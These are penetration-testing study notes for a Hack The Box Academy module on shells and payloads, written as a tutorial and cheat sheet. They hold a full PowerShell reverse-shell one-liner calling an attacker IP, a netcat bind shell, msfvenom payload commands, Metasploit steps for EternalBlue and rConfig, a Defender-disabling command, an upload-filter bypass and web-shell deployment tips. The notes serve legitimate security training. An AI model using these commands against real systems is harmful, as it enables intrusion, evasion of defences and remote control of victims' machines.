---
title: "Shells & Payloads"
description: "CPTS field notes for HTB Academy module 08, Shells & Payloads: condensed concepts, exact commands and a cheat sheet."
---

## Overview
This module is the bridge between "found a vulnerability" and "I'm in." It covers the full taxonomy of shells (bind vs reverse, native vs web) and payloads (manual one-liners vs MSFvenom vs Metasploit exploit modules), on both Windows and Linux, plus the web shell variant, and closes with detection/blue-team awareness (MITRE ATT&CK Execution/C2 tactics).

## Key Concepts
- **Shell** = text-based interface to issue OS instructions (Bash, Zsh, cmd, PowerShell). Three lenses: Computing (plain CLI), Exploitation & Security (result of exploiting a vuln to get interactive access), Web (browser-driven interface to the underlying OS via an uploaded script).
- **Payload** = code crafted to exploit a vulnerability and deliver the shell. A command language interpreter translates your instructions for the OS: knowing which interpreter is present (`env`, `ps`) tells you which syntax/commands will work.
- **Bind shell**: listener starts **on the target**, attacker connects to it. Simple but fragile: needs an open inbound port on the target, which most OS/network firewalls block by default; also requires the listener to already be running or for you to start it some other way.
- **Reverse shell**: listener starts **on the attack box**, target initiates the outbound connection. Preferred in practice: outbound traffic (esp. on common ports like 443) is far less scrutinized than inbound, since admins focus firewall effort on the perimeter/inbound direction.
- **Staged vs stageless payloads** (MSFvenom/Metasploit naming): staged payloads (e.g. `linux/x86/shell/reverse_tcp`) send a small first-stage stub that calls back to download the rest: more flexible but needs continuous network access and more memory overhead, each `/` in the name after the OS/arch marks a stage boundary. Stageless payloads (e.g. `linux/zarch/meterpreter_reverse_tcp`, `windows/meterpreter_reverse_tcp`) send everything in one shot; better for low-bandwidth/high-latency links and reduces network noise (useful for social-engineering delivery where you can't guarantee a stable follow-up connection).
- **TTY vs non-TTY shell**: a shell gained via a web exploit (e.g. the Apache user executing a PHP payload) is typically a **non-interactive/jail shell**: no prompt, and commands like `su`/`sudo` may misbehave because no shell interpreter is set in the environment for that service account. Upgrade with `python -c 'import pty; pty.spawn("/bin/sh")'` or other interpreter one-liners.
- **Web shell**: a browser-based interface to the underlying OS, gained via a file-upload or similar vulnerability. Common in external pentests since perimeters are hardened against classic services (SMB etc.) but web apps present a large surface (file upload, SQLi, RFI/LFI, command injection). Caveats: web apps may auto-delete uploads, command chaining (`whoami && hostname`) may not work, interactivity is limited, and web shells leave forensic evidence (upload logs): document hashes/paths/filenames used for the engagement report, and prefer upgrading to a reverse shell + deleting the payload when stealth matters.
- **MITRE ATT&CK** ties this module to three tactics: **Initial Access** (compromising a public-facing host/app), **Execution** (this module's core, running attacker-supplied code on the victim), **Command & Control** (maintaining access/issuing follow-on commands, ranging from cleartext Netcat to encrypted/obfuscated C2 over common allowed protocols).

## Tools & Commands

### Identifying your shell/interpreter
```bash
ps                    # linux: see which interpreter process is running (e.g. bash)
env                   # linux: SHELL=/bin/bash etc.
```
On Windows: `C:\...>` prompt = cmd.exe; `PS C:\...>` prompt = PowerShell.

### Bind shell (Netcat)
```bash
# Target (server) - start listener
nc -lvnp 7777
# Attacker (client) - connect
nc -nv 10.129.41.200 7777

# Serve an actual Bash shell over the bound port (not just a TCP text pipe)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.41.200 7777 > /tmp/f
```
Bind shells are easier to defend against: inbound connections draw more firewall/IDS scrutiny even on "normal" ports.

### Reverse shell (Windows PowerShell one-liner)
```powershell
# Attacker - listener on a common/trusted-looking port (443 = HTTPS, rarely blocked outbound)
sudo nc -lvnp 443

# Target (cmd.exe) - PowerShell reverse shell one-liner
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# If Defender blocks ("malicious content" error), disable real-time monitoring (demo-only / test labs)
Set-MpPreference -DisableRealtimeMonitoring $true
```
One-liner breakdown (as taught): `New-Object System.Net.Sockets.TCPClient(IP,PORT)` opens the socket -> `$stream.Read` loop waits for incoming bytes -> ASCII-decodes them -> `Invoke-Expression (iex)` runs the received text as a command -> result is re-encoded and written back to the stream, with a synthetic `PS <cwd>>` prompt appended each time. This is exactly what the **Nishang** `Invoke-PowerShellTcp` script automates with `-Reverse`/`-Bind` switches.

### Linux fileless/interpreter-to-shell one-liners
```bash
/bin/sh -i
perl -e 'exec "/bin/sh";'
ruby: exec "/bin/sh"              # run from a ruby script
lua: os.execute('/bin/sh')        # run from a lua script
awk 'BEGIN {system("/bin/sh")}'
find / -name nameoffile -exec /bin/awk 'BEGIN {system("/bin/sh")}' \;
find . -exec /bin/sh \; -quit
vim -c ':!/bin/sh'                # or inside vim: :set shell=/bin/sh then :shell
python -c 'import pty; pty.spawn("/bin/sh")'   # upgrade a non-tty shell to a TTY shell
```
Always check permissions/escalation surface once shelled:
```bash
ls -la <path/to/fileorbinary>
sudo -l        # needs a stable interactive shell to return output reliably
```

### Metasploit Framework (MSF)
```bash
sudo msfconsole
search smb                                   # find modules by keyword
use 56                                       # select by search-result number, or full path:
use exploit/windows/smb/psexec
options                                      # show configurable params
set RHOSTS 10.129.180.71
set SHARE ADMIN$
set SMBUser htb-student
set SMBPass 'HTB_@cademy_stdnt!'
set LHOST 10.10.14.222
exploit
```
Module path semantics (`exploit/windows/smb/psexec`): type (`exploit`) / target platform (`windows`) / attack-vector service (`smb`) / specific tool/technique (`psexec`). Default payload for many Windows exploits is `windows/meterpreter/reverse_tcp`.
```bash
# EternalBlue (MS17-010) detection + exploitation
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <target>; run
use exploit/windows/smb/ms17_010_psexec       # (also: ms17_010_eternalblue, smb_doublepulsar_rce)
set RHOSTS <target>; set LHOST <attacker ip>; exploit

# rConfig 3.9.6 (Linux web app) RCE
use exploit/linux/http/rconfig_vendors_auth_file_upload_rce
# ...set options...; exploit
```
Inside a Meterpreter session:
```bash
meterpreter > shell     # drop to native system shell (cmd.exe / /bin/sh)
meterpreter > getuid
meterpreter > ?         # list meterpreter commands
```
If a module isn't bundled with your MSF version, Rapid7's GitHub repo hosts the Ruby source: save it under `/usr/share/metasploit-framework/modules/exploits/<platform>/<proto>/` (must end in `.rb`) and `use` it directly; keep MSF updated with `apt update; apt install metasploit-framework`.

### MSFvenom (standalone payload generation)
```bash
msfvenom -l payloads                                                     # list all 592+ available payloads

# Stageless payloads for different platforms
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f elf > nameoffile.elf
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f exe > nameoffile.exe
msfvenom -p osx/x86/shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f macho > nameoffile.macho
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.10.14.113 LPORT=443 -f asp > nameoffile.asp     # web reverse shell (ASP)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f raw > nameoffile.jsp           # web reverse shell (JSP)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.113 LPORT=443 -f war > nameoffile.war           # web reverse shell (WAR, java/jsp)
```
Delivery needs creativity when there's no direct network access: email attachment, download link, flash drive (onsite), or combined with an MSF exploit module if already on the internal network. Plain unobfuscated `.exe` payloads are almost always flagged by Windows Defender: real engagements require encoding/encryption/obfuscation (only briefly touched on in this module; AV evasion is largely out of scope here).

### Windows fingerprinting (quick OS/host ID tricks)
```bash
ping <target>                      # TTL ~128 (or 64 after hops) strongly suggests Windows; ~64 = Linux, ~255 = some network gear
sudo nmap -v -O <target>           # -O OS detection; add -A -Pn if results are thin
sudo nmap -v <target> --script banner.nse   # banner-grab every open port
```

### Windows payload file types
| Type | Use |
|---|---|
| DLL | Shared code library: DLL injection/hijacking for privesc or UAC bypass |
| Batch (.bat) | DOS scripts for automated command sequences |
| VBS | Legacy client-side scripting, still relevant for phishing/macro-enabled docs |
| MSI | Windows Installer package: `msiexec` executes it, can yield an elevated reverse shell |
| PowerShell | .NET-based, most capability, but leaves command history (less stealthy than cmd) |

Payload generation/transfer resources mentioned: MSFVenom/Metasploit, **Payloads All The Things**, **Mythic C2 Framework**, **Nishang** (offensive PowerShell toolset), **Darkarmour** (obfuscated binary generator); transfer via **Impacket** (psexec/smbclient/wmi/Kerberos/smbserver), SMB shares (`ADMIN$`/`C$`), or any other open protocol (FTP/TFTP/HTTP(S)).

### CMD vs PowerShell: when to use which
- **CMD**: older/legacy hosts without PowerShell (pre-Windows 7), simple interactions, batch/`net` commands, when PowerShell Execution Policy might block you, and when you want **less logging** (CMD keeps no command history by default; PowerShell does, relevant for stealth).
- **PowerShell**: cmdlets/custom scripts, .NET object piping instead of plain text, cloud-service interaction, when stealth is a lesser concern.
- **WSL / PowerShell Core on Linux**: a noted blind spot: traffic to/from a WSL instance may bypass Windows Firewall/Defender inspection entirely; emerging, not deeply covered here but flagged as a future-module topic.

### Web shells
**Laudanum** (`/usr/share/laudanum/` on Parrot/Kali): ready-made injectable shell files for ASP, ASPX, JSP, PHP, etc.
```bash
cp /usr/share/laudanum/aspx/shell.aspx /home/tester/demo.aspx
# edit the file: set your attacker IP in the allowedIps variable, strip ASCII art/comments (avoid AV signatures)
# upload via the target app's upload function, then browse to the uploaded path to execute commands
```
**Antak Webshell** (Nishang project, ASPX/PowerShell-themed): `/usr/share/nishang/Antak-WebShell/antak.aspx`
```bash
cp /usr/share/nishang/Antak-WebShell/antak.aspx /home/administrator/Upload.aspx
# edit line 14: set a username/password so random visitors can't use your shell
# upload, browse to it, authenticate, then issue PowerShell commands directly (help lists commands)
```
**PHP web shell + Burp Suite upload-restriction bypass** (WhiteWinterWolf's PHP Web Shell, demoed against rConfig 3.9.6):
```
1. Configure browser proxy -> 127.0.0.1:8080 (Burp)
2. Attempt upload via a file field that only accepts images (.png/.jpg/.gif) -> blocked client/server-side by extension or MIME check
3. Intercept the POST request in Burp; change Content-Type from application/x-php to image/gif
4. Forward -> server accepts the upload, defaults to a placeholder image (doesn't recognize true filetype)
5. Browse directly to the uploaded path (e.g. /images/vendor/connect.php) to get a non-interactive browser-based shell
```

## Enumeration
Standard recon still applies before picking a shell/payload approach:
```bash
nmap -sC -sV -Pn <target>          # Windows: look for 135/139/445 (SMB), check smb-security-mode/signing
nmap -sC -sV <target>              # Linux: look for 21/22/80/443/111/3306 etc, note web stack versions (Apache/PHP/CentOS)
```
Questions to answer before choosing an approach: What OS/distro? What shell/programming languages are present (Python? Perl? Ruby?)? What is the system's role? What application is it hosting, and are there known CVEs for that exact version (search `<app> <version> vulnerability` / `exploit metasploit github`)?

## Exploitation / Technique Walkthrough
Two fully worked end-to-end examples from the module:
1. **Windows: EternalBlue (MS17-010)**: `nmap -v -A` reveals Server 2016 w/ SMB open -> confirm with `auxiliary/scanner/smb/smb_ms17_010` -> `exploit/windows/smb/ms17_010_psexec` with `windows/meterpreter/reverse_tcp` -> `getuid` returns `NT AUTHORITY\SYSTEM` -> `shell` drops to `cmd.exe`.
2. **Linux: rConfig 3.9.6 RCE**: `nmap -sC -sV` shows Apache/PHP/CentOS + port 3306 -> browser reveals rConfig login with visible version (3.9.6) -> search finds `rconfig_vendors_auth_file_upload_rce` -> MSF authenticates, uploads a PHP payload, triggers it, deletes it, returns a Meterpreter session running as `apache` -> `shell` gives a **non-tty** shell -> upgrade with the Python pty one-liner.

## Privilege Escalation Notes
A shell gained via a web app exploit typically lands you as a low-privilege service account (e.g. `apache`), not an admin/sudo-capable user: `sudo -l` immediately after landing is the natural next step to scope out privesc paths. Shell-escape one-liners (vim/awk/find/perl/ruby/lua) double as classic **GTFOBins-style privesc** techniques when the binary itself is runnable via `sudo`; if `sudo -l` shows one of these allowed, that's a likely instant root path. Full depth covered in **Linux Privilege Escalation** (25) / **Windows Privilege Escalation** (26).

## Cheat Sheet / Quick Reference
(From HTB's official module cheatsheet, consolidated)
| Command | Description |
|---|---|
| `xfreerdp /v:10.129.x.x /u:htb-student /p:HTB_@cademy_stdnt!` | RDP into a Windows target |
| `env` | Discover environment variables / shell interpreter in use |
| `sudo nc -lvnp <port>` | Start a Netcat listener |
| `nc -nv <ip> <port>` | Connect to a Netcat listener |
| `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f \| /bin/bash -i 2>&1 \| nc -l <ip> <port> > /tmp/f` | Bind a Bash shell to a Netcat TCP session |
| PowerShell TCPClient one-liner (see above) | Reverse shell callback from a Windows target |
| `Set-MpPreference -DisableRealtimeMonitoring $true` | Disable Windows Defender real-time monitoring |
| `use exploit/windows/smb/psexec` | MSF: establish a shell via SMB psexec |
| `shell` (inside meterpreter) | Drop into a native system shell |
| `msfvenom -p linux/x64/shell_reverse_tcp LHOST=... LPORT=... -f elf > file.elf` | Generate a Linux reverse shell stageless payload |
| `msfvenom -p windows/shell_reverse_tcp LHOST=... LPORT=... -f exe > file.exe` | Generate a Windows reverse shell stageless payload |
| `msfvenom -p osx/x86/shell_reverse_tcp LHOST=... LPORT=... -f macho > file.macho` | Generate a macOS reverse shell payload |
| `msfvenom -p windows/meterpreter/reverse_tcp LHOST=... LPORT=... -f asp > file.asp` | Generate an ASP web reverse shell payload |
| `msfvenom -p java/jsp_shell_reverse_tcp LHOST=... LPORT=... -f raw > file.jsp` | Generate a JSP web reverse shell payload |
| `msfvenom -p java/jsp_shell_reverse_tcp LHOST=... LPORT=... -f war > file.war` | Generate a WAR (java/jsp) web reverse shell payload |
| `use auxiliary/scanner/smb/smb_ms17_010` | Check EternalBlue vulnerability |
| `use exploit/windows/smb/ms17_010_psexec` | Exploit EternalBlue for a reverse shell |
| `use exploit/linux/http/rconfig_vendors_auth_file_upload_rce` | rConfig 3.9.6 RCE |
| `python -c 'import pty; pty.spawn("/bin/sh")'` | Spawn interactive shell (Python) |
| `/bin/sh -i` | Spawn interactive shell directly |
| `perl -e 'exec "/bin/sh";'` / `ruby: exec "/bin/sh"` / `lua: os.execute('/bin/sh')` | Spawn interactive shell via other interpreters |
| `awk 'BEGIN {system("/bin/sh")}'` | Spawn interactive shell via awk |
| `find / -name <file> -exec /bin/awk 'BEGIN {system("/bin/sh")}' \;` / `find . -exec /bin/sh \; -quit` | Spawn interactive shell via find |
| `vim -c ':!/bin/sh'` | Spawn interactive shell via Vim (jail-shell escape) |
| `ls -la <path>` | List files/perms |
| `sudo -l` | List sudo permissions for current user |
| `/usr/share/webshells/laudanum` | Laudanum webshells location on Parrot/Pwnbox |
| `/usr/share/nishang/Antak-WebShell` | Antak webshell location on Parrot/Pwnbox |

## Related HTB Machines / Labs
- Module's own CAT5 Security × Inlanefreight skills assessment: bind/reverse shell basics, MSF payload launch, ExploitDB-sourced payload building, Windows shell via recon-provided foothold, Linux shell via recon-provided foothold, web shell landing, "spot the shell/payload" detection exercise, and a final multi-host live-engagement challenge (3 target hosts reached via a foothold RDP box on the 172.16.0.0/23 internal network).
- Referenced retired HTB box: **Cereal** (used by IPPSEC to demonstrate ASPX web shells, ippsec.rocks timestamp search is a recommended supplementary learning resource).
- Module references EternalBlue (MS17-010) and rConfig 3.9.6 as concrete exploitation examples: both are well-known retired HTB machines/CVEs worth practicing separately.

## Gotchas & Lessons Learned
- Netcat is **not native to Windows**: relying on it there requires a prior file-transfer step (see Module 7); prefer living-off-the-land tools (PowerShell, cmd) when nothing else is confirmed present.
- Defender will block an unmodified PowerShell reverse-shell one-liner as "malicious content": expect this in any lab/demo with AV enabled; real engagements need obfuscation, not just disabling AV (which you can't do on someone else's box without authorization anyway, and doing so is itself a config change that must be in-scope and documented for the report).
- A shell from a web exploit is very likely **non-interactive/non-tty** and running as a low-privilege service account (apache, www-data, IIS AppPool identity, etc.): budget time to upgrade it before trying privesc techniques that assume a real TTY. A raw netcat/bind shell with no job control, no tab-complete, and that breaks on Ctrl+C is a sign you forgot to upgrade.
- Staged vs stageless naming convention: count the `/`-separated segments after the OS/arch: more segments after the OS generally = staged; a single fused segment (`meterpreter_reverse_tcp`) = stageless.
- MSF's `search` may not surface every known exploit for a given app/version: cross-check via Rapid7's module GitHub repo and general web search (`<app> <version> exploit metasploit github`) before concluding "no module exists."
- Web shells are forensically noisy and can be configured by the app to auto-delete after a timeout: document every payload's filename/hash/upload path/timestamp for the final report, and prefer pivoting to a reverse shell + deleting the dropped payload when operating under an evasive/stealth scope.
- Classic cleartext C2 (raw Netcat) is trivially visible to any NetFlow/packet-capture review: even just looking at traffic to/from a nonstandard "hot" port like **4444** (Meterpreter's default) is a strong anomaly signal; expect blue teams to catch unencrypted reverse shells quickly in a monitored environment.
